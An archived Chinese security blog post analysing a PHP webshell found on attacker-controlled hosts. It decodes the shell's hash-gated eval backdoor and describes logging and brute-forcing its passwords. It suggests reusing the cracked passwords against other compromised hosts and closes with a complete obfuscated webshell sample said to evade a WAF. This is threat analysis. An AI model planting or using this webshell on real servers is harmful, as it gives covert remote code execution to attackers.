---
title: 对某攻击队的Webshell进行分析
author: gh0st
blog_name: Chen's Blog
blog_url: https://gh0st.cn/
source_url: https://gh0st.cn/archives/2019-08-21/1
published_at: '2019-08-21'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- 对我⽅已拿下的攻击方⾁鸡进⾏⽇志、⽂件等分析
- 发现⼤部分肉鸡的网站根目录都存在 images.php
- 提取该文件的内容并分析：
summary: 对我⽅已拿下的攻击方⾁鸡进⾏⽇志、⽂件等分析，发现⼤部分肉鸡的网站根目录都存在 images.php，提取该文件的内容并分析：
license: 版权归原作者所有
content_hash: sha256:402329030d0ff707906c4ee00ecadd4d81ef1725990983ab4a36aa7caa269917
---

> **原文标题**：对某攻击队的Webshell进行分析
> **作者 / 博客**：gh0st（[Chen's Blog](https://gh0st.cn/)）
> **原文链接**：<https://gh0st.cn/archives/2019-08-21/1>
> **发布日期**：2019-08-21 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

August 21, 2019

> **免责声明**
>  本文仅用于技术分享与学习交流，文中涉及的技术、工具及思路仅供安全研究与合法授权测试使用。
>  任何个人或组织不得将本文内容用于非法用途，因滥用本文信息所产生的一切后果由使用者自行承担，笔者不承担任何直接或间接责任。
>  如需转载或引用，请注明出处并保持文章完整性，未经许可不得用于商业用途。

对我⽅已拿下的攻击方⾁鸡进⾏⽇志、⽂件等分析，发现⼤部分肉鸡的网站根目录都存在 images.php，提取该文件的内容并分析：

![img](./images/01.webp)

提出较为重要的那一段base64decode后的PHP代码进行分析：

```php
@session_start();//开启session

if(isset($_POST['code']))substr(sha1(md5($_POST['a'])),36)=='222f'&&$_SESSION['theCode']=$_POST['code'];if(isset($_SESSION['theCode']))@eval(base64_decode($_SESSION['theCode']));
```

**代码逻辑**：判断POST请求参数code是否有值，当满足条件时则执行`substr(sha1(md5($_POST['a'])),36)=='222f'&&$_SESSION['theCode']=$_POST['code']`，这段代码的意思为将POST请求参数a的值进行md5加密再进行sha1加密，最后从加密后的字符串的第36位开始取值（sha1加密后的值为40位，这里也就是取后4位），当后四位等于`222f`的时候条件为真则执行`$_SESSION['theCode']=$_POST['code']`（Why？**&&是逻辑与操作，如果&&的前面为false了，后面的就不会执行了，所以在这里也就间接的形成了一种判断从而必须满足后四位等于222f的条件**），最后进入该代码执行：`if(isset($_SESSION['theCode']))@eval(base64_decode($_SESSION['theCode']));`，代码如此简单就不再重复描述～

为了满足条件（`substr(sha1(md5($_POST['a'])),36)=='222f'`），我们可以采用钓鱼的方式等攻击方人员主动上钩（修改`images.php`即可）：

![img](./images/02.webp)

当攻击方人员主动连接该Webshell时会将POST请求参数a的值写入到`pass.txt`中。

但此方法较为被动，我们还可以在本地搭建一个环境搭配Burp去爆破获取后四位为`222f`的明文：

![img](./images/03.webp)

![img](./images/04.webp)

获得了：`abc123000`、`lipeng520`、`160376`这三个密码，可利用密码对其他的肉鸡再次进行反打。

**代码样本**：（测试可过安全狗）

```php
<?php

$CF='c'.'r'.'e'.'a'.'t'.'e'.'_'.'f'.'u'.'n'.'c'.'t'.'i'.'o'.'n';

$EB=@$CF('$x','e'.'v'.'a'.'l'.'(b'.'a'.'s'.'e'.'6'.'4'.'_'.'d'.'e'.'c'.'o'.'d'.'e($x));');

$EB('QHNlc3Npb25fc3RhcnQoKTtpZihpc3NldCgkX1BPU1RbJ2NvZGUnXSkpc3Vic3RyKHNoYTEobWQ1KCRfUE9TVFsnYSddKSksMzYpPT0nMjIyZicmJiRfU0VTU0lPTlsndGhlQ29kZSddPSRfUE9TVFsnY29kZSddO2lmKGlzc2V0KCRfU0VTU0lPTlsndGhlQ29kZSddKSlAZXZhbChiYXNlNjRfZGVjb2RlKCRfU0VTU0lPTlsndGhlQ29kZSddKSk7');

?>
```
